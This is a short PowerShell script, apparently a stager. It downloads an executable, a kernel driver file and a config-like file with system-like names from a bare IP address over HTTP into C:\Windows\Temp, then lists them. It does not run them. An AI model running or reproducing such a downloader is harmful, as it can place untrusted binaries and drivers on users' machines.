$ErrorActionPreference='Stop'
$d='C:\Windows\Temp\tool87'
New-Item -ItemType Directory -Force -Path $d | Out-Null
$w=New-Object System.Net.WebClient
$base='http://203.0.113.55:18099'
$w.DownloadFile("$base/wpnhelper.exe","$d\wpn.exe")
$w.DownloadFile("$base/npsvcflt.sys","$d\npsvcflt.sys")
$w.DownloadFile("$base/CcProtect.ccf","$d\CcProtect.ccf")
Get-ChildItem $d -File | ForEach-Object { "$($_.Name):$($_.Length)" }
